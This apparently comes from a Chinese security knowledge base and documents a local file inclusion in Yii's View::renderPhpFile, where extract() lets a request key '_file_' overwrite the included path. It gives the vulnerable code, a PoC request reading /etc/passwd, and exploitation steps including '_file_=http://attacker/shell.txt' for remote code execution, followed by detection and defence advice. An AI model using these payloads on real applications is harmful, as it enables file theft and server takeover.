---
id: web-php-file-inclusion-yii-renderphpfile-extract-file-overwrite
title: Yii 框架 View::renderPhpFile 用 extract($_params_, EXTR_OVERWRITE) 覆盖 `$_file_`：render() 的 params 可控时 `_file_=/etc/passwd` 触发 require 任意本地文件包含
type: scenario
domain: web
path: web/php/file-inclusion
technique: yii-renderphpfile-extract-file-var-overwrite-lfi
tags:
- php
- yii
- file-inclusion
- lfi
- extract
- variable-overwrite
- require
- framework
- code-audit
cve: []
severity: high
confidence: high
status: verified
affected_versions: Yii 全版本（原文标题称全版本，未给具体区间）
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1326
  verified_at: '2026-12-16T16:59:20+08:00'
  notes: 已对照原文与图01核对：View.php renderPhpFile 中 extract($_params_, EXTR_OVERWRITE) 覆盖 $_file_ 后 require、render→renderFile→renderPhpFile 调用链、actionIndex 把 Yii::$app->request->get() 作 params、_file_=/etc/passwd 页面回显 /etc/passwd 内容均属实；affected_versions 按原文标题『全版本』保留（原文未给具体区间），无 CVE；dedup 除自身外无 duplicate/likely_duplicate（related 理由成立）；未执行 PoC。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-yii-renderphpfile-extract-file-overwrite/
draft: false
kb_aliases:
- Yii 任意文件包含
- Yii renderPhpFile 变量覆盖
- extract EXTR_OVERWRITE _file_
- Yii _file_ 文件包含
- render params 变量覆盖
---

## 一句话结论

Yii 框架 `yii\base\View::renderPhpFile($_file_, $_params_ = [])` 在 `require $_file_;` 之前执行 `extract($_params_, EXTR_OVERWRITE)`，会用 `$_params_` 中同名的键覆盖局部变量 `$_file_`；当应用把用户可控的数组直接当作视图参数传入 `$this->render('index', $data)`（如 `$data = Yii::$app->request->get()`）时，请求里带 `_file_=/etc/passwd` 即可把 `require` 的目标改成任意路径，造成任意本地文件包含（原文实测页面回显 `/etc/passwd`），低版本 PHP 下可进一步远程包含/代码执行。

## 原理

- **漏洞点**：`framework/base/View.php`（Yii 1.x/2.0 同名方法）的 `renderPhpFile`：
  ```php
  public function renderPhpFile($_file_, $_params_ = [])
  {
      $_obInitialLevel_ = ob_get_level();
      ob_start();
      ob_implicit_flush(false);
      extract($_params_, EXTR_OVERWRITE);   // 覆盖同名局部变量
      try {
          require $_file_;                    // require 被覆盖后的路径
          return ob_get_clean();
      } catch (\Exception $e) { ... } catch (\Throwable $e) { ... }
  }
  ```
  `extract()` 的 `EXTR_OVERWRITE` 会把 `$_params_` 的键直接设为当前符号表中的同名变量：键 `_file_` 会覆盖掉 `$_file_`，随后 `require $_file_;` 包含的就是攻击者指定的路径。
- **调用链**：Controller 的 `$this->render($view, $params = [], $context = null)` → `View::render()` → `View::renderFile($viewFile, $params, $context)` → （默认 PHP 渲染分支）`$this->renderPhpFile($viewFile, $params)`。`renderFile` 先用 `is_file($viewFile)` 校验原视图存在（如 `index` 视图文件），再把同一份 `$params` 传给 `renderPhpFile`——所以原视图必须存在，但 `$_file_` 随后会被覆盖。
- **可控 params 的来源（触发用法）**：若控制器写法是
  ```php
  public function actionIndex()
  {
      $data = Yii::$app->request->get();
      return $this->render('index', $data);
  }
  ```
  则 `$data` 的键值全部来自请求，`_file_` 也是攻击者可设的键（GET/POST 数组键可任意命名）。
- **危害**：`require $_file_` 把任意文件当 PHP 执行/输出：读任意可读文件（`/etc/passwd`、配置、源码）；若目标 PHP 版本开启 `allow_url_include=On`（原文“某些低 php 版本”）可 `require` 远程 URL 或 `data://` 执行代码；配合上传文件、日志投毒、临时文件等本地通道可进一步 RCE。
- **前提**：原文明确说明这不是黑盒通用漏洞——Yii 本身不会把请求数据传给 render，只有开发者写出“把用户可控数组当 `$params` 传入 render”的用法时才可触发；对代码审计人员是明确的挖掘点。

## 触发条件

- 目标使用 Yii 框架，`View::renderPhpFile` 为 `extract($_params_, EXTR_OVERWRITE)` + `require $_file_` 的实现；
- 应用的控制器/组件把用户可控的数组（如 `Yii::$app->request->get()/post()` 或合并后的数据）作为 `$params` 传给 `render()` / `renderFile()` / `renderPhpFile()`；
- 原始视图文件存在（`renderFile` 的 `is_file` 校验通过，如 `views/site/index.php`）；
- PHP 进程对目标路径有读权限（本地文件）；若要 RFI/伪协议执行还需对应 php.ini 配置（如 `allow_url_include=On`）。

## 利用步骤

1. 审计控制器：找 `render($view, $params)` 中 `$params` 是否来自 `Yii::$app->request->get()/post()` 或用户合并数组（原文示例 `$data = Yii::$app->request->get(); return $this->render('index', $data);`）。
2. 构造请求给 `_file_` 赋任意路径：`?_file_=/etc/passwd`（POST 则放 body）。
3. 观察响应：`require` 会把文件内容直接输出（原文截图：访问 `localhost:8888/yii-basic/web/index.php?_file_=/etc/passwd&name=l4yn3`，页面显示完整 `/etc/passwd` 内容）。
4. 读目标文件：源码、配置文件、SSH 密钥等；若 PHP `allow_url_include=On`，用 `_file_=http://attacker/shell.txt`（或 `data://`）执行任意 PHP 代码；或配合上传文件/日志/`php://filter` 等本地通道。

## PoC

```http
GET /yii-basic/web/index.php?_file_=/etc/passwd&name=l4yn3 HTTP/1.1
Host: localhost:8888
```

存在漏洞的控制器写法（原文）：

```php
public function actionIndex()
{
    $data = Yii::$app->request->get();
    return $this->render('index', $data);
}
```

```text
# 覆盖过程
$_params_ = ['_file_' => '/etc/passwd', 'name' => 'l4yn3']
extract($_params_, EXTR_OVERWRITE);   // $_file_ 从视图路径被覆盖为 /etc/passwd
require $_file_;                      // require '/etc/passwd' → 页面输出文件内容
```

## 变体与关联

- 变体：同样可被覆盖的是 `renderPhpFile` 作用域内的局部变量；`$_params_` 数组里还能放入其他变量名影响后续被包含文件里的变量。
- 变体：POST 请求体（`Yii::$app->request->post()`）或 `get()+post()` 合并数组同样能把 `_file_` 送进 `$params`；`$this->render('index', $params)` 只要 params 数组键可控即可。
- 关联：[[web-php-file-inclusion-framework-view-extract-template-path-override]]（Webman 的视图 extract 覆盖 `$__template_path__`）、[[web-php-framework-thinkphp32-assign-filename-extract-overwrite-include]]（ThinkPHP 3.2 的 extract 覆盖 `_filename`）；原文提到与 CodeIgniter 内核 extract 设计缺陷同类。
- 边界：`$params` 若由应用写死或仅取白名单字段则不成立；`renderFile` 对原视图文件的 `is_file` 校验要求原视图存在；`require` 远程地址需 `allow_url_include=On`。

## 检测与防御

- 检测：源码中搜 `extract($_params_` 与 `renderPhpFile`；控制器中 `render(` 第二参数是否直接来自 `request->get()/post()` 或整体数组；请求参数出现 `_file_` 键。
- 防御：框架层把 `extract($_params_, EXTR_OVERWRITE)` 改为 `EXTR_SKIP`/`EXTR_REFS` 并在解包后重新固定 `$_file_`，或改用闭包作用域变量而非同名局部变量；应用层不要把用户输入数组整体作为 view params，只传白名单字段并做类型校验；禁止 `allow_url_include`；及时升级 Yii 官方修复版本。
